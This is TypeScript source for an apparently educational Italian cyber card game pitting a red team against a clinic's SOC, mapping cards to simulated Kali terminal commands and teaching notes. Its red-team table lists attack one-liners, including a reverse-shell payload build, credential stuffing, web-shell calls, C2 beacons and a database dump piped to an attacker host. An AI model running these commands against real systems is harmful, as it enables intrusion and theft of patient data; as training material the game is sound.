import { BLUE_CARDS, RED_CARDS } from '../engine/data';
import { AREAS, GameAction, GameState, PlayerSide } from '../engine/types';
import { BLUE_SIM } from './kali/blue';
import { RED_SIM } from './kali/red';
import { creaCtx, L, SimLine } from './kali/sim';
import { Schermo, schermoBlue, schermoRed, schermoSoc } from './kali/schermi';
import { bloccoVistoDalRed, socView } from './kali/soc';

export type TerminalLineTone = 'plain' | 'ok' | 'warn' | 'err' | 'info' | 'dim';

export interface TerminalLine {
  text: string;
  tone?: TerminalLineTone;
  /** Pausa in ms prima che la riga compaia (tempo realistico del tool). */
  ms?: number;
  /** Spiegazione didattica della riga. */
  nota?: string;
}

export interface TerminalEntry {
  id: number;
  side: PlayerSide;
  visibleTo: PlayerSide | 'both';
  round: number;
  cardId?: string;
  command: string;
  output: TerminalLine[];
  /** Come leggere questo output: spiegazione generale del comando. */
  spiega?: string;
  /** Schermata simulata dell'app usata (browser, posta, SIEM...). */
  schermo?: Schermo | null;
}

/** Realistic Kali Linux offensive commands for all 60 Red Team cards (K1-K7) */
export const RED_CARD_COMMANDS: Record<string, string> = {
  // K1 — Reconnaissance
  'K1-01': 'googler --noprompt \'site:santavenera.lab filetype:pdf OR intitle:"index of"\'',
  'K1-02': 'theHarvester -d santavenera.lab -b all',
  'K1-03': 'sherlock --timeout 5 santavenera_staff && exiftool ./osint_photos/*.jpg',
  'K1-04': 'shodan search \'hostname:santavenera.lab OR org:"Clinica Santa Venera"\'',
  'K1-05': 'h8mail -t @santavenera.lab -c hibp_config.ini',
  'K1-06': 'curl -s "https://urlscan.io/api/v1/search/?q=domain:santavenera.lab" | jq .results[0]',
  'K1-07': 'xforce-cli --lookup santavenera.lab --enrich-cve',
  'K1-08': 'whois santavenera.lab && dig santavenera.lab ANY +short',
  'K1-09': 'nmap -sS -sV -p- vpn.santavenera.lab',
  'K1-10': 'dirb https://www.santavenera.lab /usr/share/wordlists/dirb/common.txt',
  'K1-11': 'wpscan --url https://www.santavenera.lab --enumerate vp,u',
  'K1-12': 'nikto -h https://referti.santavenera.lab',
  'K1-13': 'gvm-cli --gmp-username admin socket --xml "<start_task target=santavenera.lab/>"',
  'K1-14': 'recon-notes --physical --site "Clinica Santa Venera" --log-badges',
  'K1-15': 'voip-cli --call helpdesk@santavenera.lab --pretext survey',

  // K2 — Weaponization
  'K2-01': 'msfvenom -p windows/meterpreter/reverse_https LHOST=10.8.0.4 LPORT=443 -f vba -o referto_macro.docm',
  'K2-02': 'evilginx2 -p ./phishlets/santavenera-login.yaml -d santavenera-portal.org',
  'K2-03': 'rubberducky-encode -i payload_ehr.txt -o /media/usb/inject.bin',
  'K2-04': 'searchsploit -m exploits/linux/remote/vpn_rce_cve.py',
  'K2-05': 'grep "@santavenera.lab" /opt/breaches/combolist_2026.txt > creds_sv.txt',
  'K2-06': 'voiceclone-cli --sample director_clip.wav --script ./pretext_helpdesk.txt',

  // K3 — Delivery
  'K3-01': 'gophish-cli campaign launch --list all_staff.csv --template urgenza_hr.html',
  'K3-02': 'swaks --to primario@santavenera.lab --attach referto_macro.docm --server mail.santavenera.lab',
  'K3-03': 'curl -X POST -F "file=@referto_infetto.pdf" https://referti.santavenera.lab/upload',
  'K3-04': 'ops-log --drop-usb --zone "Sala Attesa" --label "Turni_Reparto_2026"',
  'K3-05': 'asterisk-cli -rx "originate SIP/helpdesk_sv extension pretext_reset"',
  'K3-06': 'proxmark3 -c "lf hid clone -r 2004a1b2c3" # badge clone corsia',
  'K3-07': 'sip-call --spoof direttore@santavenera.lab --audio ./deepfake_urgent.wav',

  // K4 — Exploitation
  'K4-01': 'msfconsole -q -x "use exploit/multi/handler; set LPORT 443; run"',
  'K4-02': 'msfconsole -q -x "use exploit/vpn/ssl_rce; set RHOSTS vpn.santavenera.lab; exploit"',
  'K4-03': 'python3 wp_plugin_rce.py --url https://www.santavenera.lab --cmd "id"',
  'K4-04': 'sqlmap -u "https://referti.santavenera.lab/view?id=1" --batch --dbs',
  'K4-05': 'hydra -C creds_sv.txt https-post-form "portal.santavenera.lab:/login:u=^USER^&p=^PASS^:F=err"',
  'K4-06': 'medusa -h iot-gw.santavenera.lab -u admin -p admin -M ssh',
  'K4-07': 'xfreerdp /v:rdp.santavenera.lab /u:operatore /p:Clinica2024!',
  'K4-08': 'ssh -i vendor_key.pem maint@gw-fornitore.santavenera.lab',
  'K4-09': 'powershell.exe -ep bypass -f \\\\10.8.0.4\\share\\dump_session.ps1',
  'K4-10': 'autorun-trigger --dev /dev/sdb1 --exec stage2_loader.exe',

  // K5 — Installation
  'K5-01': 'curl -s "https://www.santavenera.lab/uploads/.cache.php?c=whoami"',
  'K5-02': 'schtasks /create /tn "SvHealthSync" /tr "C:\\ProgramData\\svchost_upd.exe" /sc onlogon',
  'K5-03': 'linpeas.sh -a && sudo -l # privilege escalation -> SYSTEM/root',
  'K5-04': 'crackmapexec smb 10.10.20.0/24 -u admin -H $NTLM_HASH --exec-method wmiexec',
  'K5-05': 'wmic /node:ehr-db.santavenera.lab process call create "powershell -enc JAB..."',
  'K5-06': "curl -s -b 'PHPSESSID=hijacked_tok' -H 'Authorization: Bearer eyJhbG...' https://portal.santavenera.lab/api/me",
  'K5-07': 'tar -czf /tmp/.sv_stage.tar.gz /var/ehr/referti && openssl enc -aes-256-cbc -in /tmp/.sv_stage.tar.gz -out /tmp/.cache.bin',
  'K5-08': 'mfa-bomb --target m.rossi@santavenera.lab --count 25 --spoof-it-helpdesk',

  // K6 — Command & Control
  'K6-01': 'sliver-client --mtls c2.red-ops.net --beacon https://ehr.santavenera.lab --jitter 30s',
  'K6-02': 'dnscat2 --dns server=ns1.red-ops.net,domain=cdn-sv.net --secret=sv2026',
  'K6-03': 'mirai-c2 --botnet iot_sv_cams --scan-telnet --enroll-nodes 42',
  'K6-04': 'curl -s -X POST https://hooks.cloud-relay.example/v1/sync -H "Content-Type: application/json" -d \'{"node":"ehr-01","cmd":"poll"}\'',
  'K6-05': "curl -s 'https://api.telegram.org/bot<TOKEN>/getUpdates?offset=-1' | jq -r '.result[].message.text'",

  // K7 — Actions on Objectives
  'K7-01': 'psql -h ehr-db.santavenera.lab -U ehr_ro -c "SELECT * FROM cartelle_cliniche LIMIT 50;"',
  'K7-02': 'pg_dump -h ehr-db.santavenera.lab cartelle_cliniche | gzip | curl -T - https://drop.red-ops.net/dump.gz',
  'K7-03': 'wget -q https://www.santavenera.lab/backup/ehr_dump_2026.sql.gz',
  'K7-04': 'psql -h ehr-db.santavenera.lab -c "UPDATE cartelle_cliniche SET terapia=\'ERR\' WHERE active=true;"',
  'K7-05': 'sv-crypt --encrypt --target /mnt/ehr_storage --ext .locked --note RANSOM_NOTE.txt',
  'K7-06': 'hping3 --flood -S -p 443 prenotazioni.santavenera.lab',
  'K7-07': 'leak-site-cli --publish --org "Clinica Santa Venera" --countdown 48h',
  'K7-08': 'hugo-deploy --domain santavenera-news.org --post ./falso_comunicato.md',
  'K7-09': 'social-hijack --account @ClinicaSantaVenera --post ./disinfo_banner.txt',
};

/** Realistic Kali / Linux SOC defensive commands for all 36 Blue Team cards (BP/BD/BR) */
export const BLUE_CARD_COMMANDS: Record<string, string> = {
  // Prevention (BP)
  'BP-01': 'apt-get update && patch-ctl apply --critical --verify-cve',
  'BP-02': 'ansible-playbook hardening_sv.yml --tags "disable-default-creds,close-dir-index"',
  'BP-03': 'mfa-ctl enforce --scope vpn,ehr,social --fido2 --revoke-stale-tokens',
  'BP-04': 'modsecurity-ctl --mode Block --ruleset OWASP-CRS-4 --target www,referti',
  'BP-05': 'nft -f /etc/nftables/sv_segmentation.conf # isolate VLAN-MED & VLAN-IOT',
  'BP-06': 'rspamd-ctl --enable-sandbox --quarantine-macros --strict-dmarc',
  'BP-07': 'soc-awareness --launch-sim phishing_q2 --enroll-all-staff',
  'BP-08': 'helpdesk-policy --enforce-callback --out-of-band-verify --close V-PERS-2',
  'BP-09': 'usbguard set-default-policy block && badge-ctl audit-doors --close V-FIS-2',
  'BP-10': 'vendor-gw --enforce-ztna --revoke-shared-vpn --close V-FORN-1,V-FORN-2',
  'BP-11': 'pam-ctl --least-privilege --jit-elevation --block-lateral-k5-k7',
  'BP-12': 'pgcrypto-ctl --enable-tde --encrypt-table cartelle_cliniche --kms-hsm',
  'BP-13': 'borg create --immutable /mnt/offline-vault::ehr-{now} /var/lib/ehr',
  'BP-14': 'clinic-comms --broadcast-prebunking "Nessuna richiesta dati via SMS/email"',

  // Detection (BD)
  'BD-01': 'wazuh-ctl status && siem-correlate --enable-soc-boost +1',
  'BD-02': 'suricata -c /etc/suricata/suricata.yaml -i eth0 --detect-scans',
  'BD-03': 'goaccess /var/log/nginx/access.log --alert-on "dirb|nikto|wpscan"',
  'BD-04': 'edr-agent --realtime-monitor --block-injection --telemetry full',
  'BD-05': 'dlp-ehr --watch-queries --alert-bulk-export --threshold 10rows/min',
  'BD-06': 'dnstwist --registered santavenera.lab && social-watch --brand SantaVenera',
  'BD-07': 'cctv-soc --link-badge-logs --enable-physical-boost +1',
  'BD-08': 'soc-hotline --enable-internal-report --boost +1',
  'BD-09': 'xforce-feed --pull-iocs --inspect-threat-queue --reorder',
  'BD-10': 'hibp-domain-check --domain santavenera.lab --force-pw-reset-if-pwned',
  'BD-11': 'openvas-cli --internal-va --scan-surface santavenera.lab',
  'BD-12': 'pentest-audit --scope all --enumerate-vulns --intel-adversary',
  'BD-13': 'honeypot-ehr --deploy-decoy-record "Paziente_Civetta_00" --trap-k7',

  // Response (BR)
  'BR-01': 'ir-playbook --activate-dual-defense --combine-primaries',
  'BR-02': 'edr-agent isolate-host --drop-network --purge-k4',
  'BR-03': 'velociraptor hunt --artifact Linux.Detection.Chain --eradicate',
  'BR-04': 'keycloak-cli --rotate-all-secrets --revoke-i-cred --kill-sessions',
  'BR-05': 'borg extract /mnt/offline-vault::ehr-latest --restore-ehr --clear-ransomware',
  'BR-06': 'gdpr-cli --notify-garante --art33 --within-72h --seal-report',
  'BR-07': 'clinic-comms --verified-advisory --restore-patient-trust',
  'BR-08': 'registrar-abuse --takedown-lookalike santavenera-portal.org --sinkhole-dns',
  'BR-09': 'social-sec --lock-official-account --publish-official-denial',
};


const asLines = (l: SimLine[]): TerminalLine[] => l;

/** Comando e output reali che il SOC vede quando arriva un attacco. */
function socEntry(
  redId: string,
  prev: GameState,
  next: GameState,
  nextId: () => number,
  extra: TerminalLine[] = []
): TerminalEntry | null {
  const v = socView(redId);
  if (!v) return null;
  const ctx = creaCtx(prev, next, `soc-${redId}`);
  const schermo = schermoSoc(redId, ctx);
  return {
    id: nextId(),
    side: 'Blue',
    visibleTo: 'Blue',
    round: prev.round,
    cardId: redId,
    command: v.cmd,
    output: [...asLines(v.righe(ctx)), ...extra],
    spiega: v.spiega,
    schermo,
  };
}

/**
 * Genera comando + output realistici confrontando lo stato PRIMA (`prev`) e DOPO (`next`)
 * di un'azione. Il Red vede i suoi tool, il Blue vede le tracce nei log della clinica.
 */
export function buildTerminalEntries(
  prev: GameState,
  action: GameAction,
  next: GameState,
  nextId: () => number
): TerminalEntry[] {
  const entries: TerminalEntry[] = [];
  const round = prev.round;

  // 1. RED: RICOGNIZIONE K1
  if (action.type === 'RED_USA_K1') {
    const c = RED_CARDS[action.cardId];
    if (!c) return entries;
    const baseCmd = RED_CARD_COMMANDS[c.id] || c.command || `recon-tool ${c.id.toLowerCase()} santavenera.lab`;
    const targetSuffix = action.targetAreas?.length ? ` # aree: ${action.targetAreas.join(',')}` : '';
    const ctx = creaCtx(prev, next, c.id, { bersagli: action.targetAreas ?? [] });
    const sim = RED_SIM[c.id];

    let out: TerminalLine[];
    if (c.webtool && ctx.waf) {
      out = [
        L('[-] HTTP/1.1 403 Forbidden', 'err', 500, 'Il WAF della clinica riconosce lo scanner dal suo comportamento e dal User-Agent e lo blocca.'),
        L('[-] ModSecurity: Access denied with code 403 (phase 2). Matched "scanner detection" rule 913100', 'err', 100),
        L('[!] Nessun dato raccolto sul perimetro web', 'warn', 200),
      ];
    } else {
      out = sim ? asLines(sim.run(ctx)) : [L(`[*] Scan completed on santavenera.lab`, 'info')];
    }

    entries.push({
      id: nextId(),
      side: 'Red',
      visibleTo: 'Red',
      round,
      cardId: c.id,
      command: `${baseCmd}${targetSuffix}`,
      output: out,
      spiega: sim?.spiega,
      schermo: c.webtool && ctx.waf ? null : schermoRed(c.id, 'run', ctx),
    });

    // Il Blue vede le tracce solo se la scansione è rumorosa (cubetto) o bloccata dal WAF.
    const newCubes = AREAS.filter((a) => !prev.superficie[a].cubettoRosso && next.superficie[a].cubettoRosso);
    if (c.webtool && ctx.waf) {
      entries.push({
        id: nextId(),
        side: 'Blue',
        visibleTo: 'Blue',
        round,
        cardId: 'BP-04',
        command: 'tail -n 2 /var/log/modsecurity/audit.log',
        output: [
          L(`[client 203.0.113.47] ModSecurity: Access denied with code 403. Matched rule 913100 "Found User-Agent associated with security scanner" [hostname "www.santavenera.lab"]`, 'warn', 300),
          L('[+] Richiesta scartata: lo scanner non ha raccolto informazioni', 'ok', 200),
        ],
        spiega: 'Il WAF ha riconosciuto lo scanner del Red e ha risposto 403. Il SOC vede il tentativo nel log di audit.',
      });
    } else if (c.active && newCubes.length > 0) {
      const e = socEntry(c.id, prev, next, nextId, [
        L(`[*] Area segnata come osservata: ${newCubes.join(', ')}`, 'info', 200),
      ]);
      if (e) entries.push(e);
    }
    return entries;
  }

  // 2. RED COMPRA UNA CARTA (fasi 2-7)
  if (action.type === 'RED_COMPRA') {
    const c = RED_CARDS[action.cardId];
    if (!c) return entries;
    const cmd = RED_CARD_COMMANDS[c.id] || `exploit-exec --module ${c.id.toLowerCase()} santavenera.lab`;
    const sim = RED_SIM[c.id];
    const ctx = creaCtx(prev, next, c.id);

    if (c.phase === 2) {
      // Preparazione: avviene sul computer del Red, il Blue non vede nulla.
      entries.push({
        id: nextId(),
        side: 'Red',
        visibleTo: 'Red',
        round,
        cardId: c.id,
        command: cmd,
        output: [
          ...(sim ? asLines(sim.run(ctx)) : [L(`[+] Modulo ${c.id} (${c.name}) pronto`, 'ok')]),
          ...(c.unlocks.length ? [L(`[*] Prossimi passi sbloccati: ${c.unlocks.map((u) => RED_CARDS[u]?.name ?? u).join(', ')}`, 'info', 200)] : []),
          L('[*] Nessuna traccia lasciata: tutto è avvenuto sulla macchina del Red', 'dim', 150,
            'L\'armamento non tocca i sistemi della clinica, per questo il SOC non può vederlo.'),
        ],
        spiega: sim?.spiega,
        schermo: schermoRed(c.id, 'run', ctx),
      });
      return entries;
    }

    const atk = next.attaccoInCorso ?? (next.ultimoEsito && next.ultimoEsito.cardId === c.id ? next.ultimoEsito : null);
    const forza = atk ? atk.punteggio : (c.score ?? 0);
    const cat = c.categoria!;
    entries.push({
      id: nextId(),
      side: 'Red',
      visibleTo: 'Red',
      round,
      cardId: c.id,
      command: cmd,
      output: [
        ...(sim ? asLines(sim.run(ctx)) : []),
        L(`[*] Attacco ${CAT_NOME[cat]} · forza ${forza}`, 'dim', 200,
          'Ogni attacco ha una categoria e una forza: lo ferma solo una difesa della stessa categoria con forza uguale o maggiore.'),
        L('[*] In attesa della risposta del bersaglio...', 'dim', 200),
      ],
      spiega: sim?.spiega,
      schermo: schermoRed(c.id, 'run', ctx),
    });

    const soc = socEntry(c.id, prev, next, nextId, [
      L(`[!] ALLARME: attacco ${CAT_NOME[cat]} in corso (forza ${forza})`, 'err', 300,
        `Per fermarlo serve una difesa ${CAT_NOME[cat]} di forza ${forza} o più.`),
    ]);
    if (soc) entries.push(soc);

    // Risolto subito (nessuna Risposta da decidere)
    if (next.fase !== 'RISPOSTA_BLUE' && next.ultimoEsito && next.ultimoEsito !== prev.ultimoEsito) {
      entries.push(...esitoEntries(prev, next, nextId));
    }
    return entries;
  }

  // 3. BLUE GIOCA UNA CARTA
  if (action.type === 'BLUE_GIOCA_CARTA') {
    const cid = prev.blue.mano[action.handIndex];
    const b = cid ? BLUE_CARDS[cid] : null;
    if (!b) return entries;

    let cmd = BLUE_CARD_COMMANDS[b.id] || `soc-ctl apply --control ${b.id.toLowerCase()}`;
    if (action.targetArea) cmd += ` --area ${action.targetArea}`;
    if (action.targetAreas?.length) cmd += ` --areas ${action.targetAreas.join(',')}`;

    const ctx = creaCtx(prev, next, b.id, {
      bersagli: action.targetAreas ?? (action.targetArea ? [action.targetArea] : []),
    });
    const sim = BLUE_SIM[b.id];
    const out: TerminalLine[] = sim ? [...asLines(sim.run(ctx))] : [L(`[+] Eseguito [${b.id}] ${b.name}`, 'ok')];
    const inCampo = b.ruolo === 'difesa' || b.ruolo === 'supporto' || b.ruolo === 'effetto';

    if (inCampo) {
      out.push(L(`[*] Controllo attivo nello slot #${next.blue.slot.length} (coperto: il Red non sa quale sia)`, 'dim', 200));
      if (b.ruolo === 'difesa' && b.categoria) {
        out.push(L(`[*] Difesa ${CAT_NOME[b.categoria]} · forza ${b.score}`, 'info', 100,
          `Ferma gli attacchi ${CAT_NOME[b.categoria]} fino a forza ${b.score}.`));
      }
      if (action.sostituisciSlotUid) {
        const old = prev.blue.slot.find((x) => x.uid === action.sostituisciSlotUid);
        if (old) out.push(L(`[*] Sostituito: ${BLUE_CARDS[old.id].name}`, 'dim', 100));
      }
    }

    const isPrivate = inCampo || ['BD-09', 'BD-10', 'BD-11', 'BD-12'].includes(b.id);
    entries.push({
      id: nextId(),
      side: 'Blue',
      visibleTo: isPrivate ? 'Blue' : 'both',
      round,
      cardId: b.id,
      command: cmd,
      output: out,
      spiega: sim?.spiega,
      schermo: schermoBlue(b.id, ctx),
    });
    return entries;
  }

  // 4. BLUE DECIDE SE USARE UNA CARTA RISPOSTA
  if (action.type === 'BLUE_RISPOSTA') {
    return esitoEntries(prev, next, nextId, action.handIndex !== null ? prev.blue.mano[action.handIndex] : null);
  }

  return entries;
}

const CAT_NOME: Record<string, string> = { RETE: 'Rete', WEB: 'Web', ACCESSI: 'Accessi', PERSONE: 'Persone', PC: 'PC', DATI: 'Dati' };

/** Voci del terminale per l'esito di un attacco (lato Blue e lato Red). */
function esitoEntries(prev: GameState, next: GameState, nextId: () => number, rispostaId: string | null = null): TerminalEntry[] {
  const out: TerminalEntry[] = [];
  const e = next.ultimoEsito;
  if (!e) return out;
  const c = RED_CARDS[e.cardId];
  const sim = RED_SIM[e.cardId];
  const round = prev.round;
  const ctx = creaCtx(prev, next, `esito-${e.cardId}`, { difese: e.difeseUsate, pazienti: e.pazienti });
  const deltaFatt = next.fatturato - prev.fatturato;

  // Blue
  const blueCmd = rispostaId ? BLUE_CARD_COMMANDS[rispostaId] ?? `soc-defend --card ${rispostaId}` : 'journalctl -p warning -n 3 --no-pager';
  const blueOut: TerminalLine[] = [];
  if (!e.riuscito) {
    blueOut.push(L(`[+] ATTACCO FERMATO: ${c.name} (${CAT_NOME[e.categoria]} ${e.punteggio}) contro difesa ${e.difesa}`, 'ok', 400,
      'La difesa della stessa categoria aveva forza uguale o maggiore.'));
    if (e.difeseUsate.length) blueOut.push(L(`[+] Difese usate: ${e.difeseUsate.map((id) => BLUE_CARDS[id]?.name ?? id).join(' + ')}`, 'info', 150));
  } else {
    blueOut.push(L(e.difesa > 0
      ? `[-] Difesa insufficiente: ${CAT_NOME[e.categoria]} ${e.difesa} contro attacco ${e.punteggio}`
      : `[-] Nessuna difesa ${CAT_NOME[e.categoria]} schierata contro ${c.name}`, 'err', 400,
      e.difesa > 0 ? 'Serviva una difesa più forte in questa categoria.' : 'Senza una difesa di quella categoria, l\'attacco passa sempre.'));
    if (deltaFatt < 0) blueOut.push(L(`[!] Impatto: ${deltaFatt} Fatturato (ora ${next.fatturato})`, 'err', 200));
    if (e.pazienti.length) blueOut.push(L(`[!] Cartelle coinvolte: ${e.pazienti.join(', ')}`, 'err', 200));
    if (next.sanzioniDaAnnullare > prev.sanzioniDaAnnullare) {
      blueOut.push(L('[!] Furto di dati personali: sanzione del Garante (−1 Fatturato). Si annulla con la Notifica al Garante.', 'warn', 200,
        'Il GDPR obbliga a notificare le violazioni di dati personali entro 72 ore.'));
    }
  }
  out.push({ id: nextId(), side: 'Blue', visibleTo: 'both', round, cardId: rispostaId ?? e.cardId, command: blueCmd, output: blueOut });

  // Red
  out.push({
    id: nextId(),
    side: 'Red',
    visibleTo: 'both',
    round,
    cardId: e.cardId,
    command: `# esito: ${c.name}`,
    output: !e.riuscito
      ? [...asLines(bloccoVistoDalRed(ctx)), L('[-] Attacco fermato: riprovalo dal prossimo round', 'warn', 200)]
      : [
          ...(sim?.ok ? asLines(sim.ok(ctx)) : [L(`[+] ${c.name}: riuscito`, 'ok', 400)]),
          ...(deltaFatt < 0 ? [L(`[+] Danno alla clinica: ${deltaFatt} Fatturato`, 'ok', 200)] : []),
          ...(next.puntiCartelle > prev.puntiCartelle ? [L(`[+] Punti attacco: ${next.puntiCartelle}`, 'ok', 150)] : []),
        ],
    schermo: e.riuscito ? schermoRed(e.cardId, 'ok', ctx) : null,
  });

  // Cartelle colpite (azioni sui dati)
  if (e.riuscito && e.pazienti.length && sim?.dati) {
    out.push({
      id: nextId(),
      side: 'Red',
      visibleTo: 'Red',
      round,
      cardId: e.cardId,
      command: RED_CARD_COMMANDS[e.cardId] ?? 'ehr-exfil --records',
      output: asLines(sim.dati(ctx)),
      spiega: 'Ogni riga è la cartella clinica di una persona: diagnosi, terapie, esami. Per questo i dati sanitari sono tra i più protetti dal GDPR.',
      schermo: schermoRed(e.cardId, 'dati', ctx),
    });
  }
  return out;
}
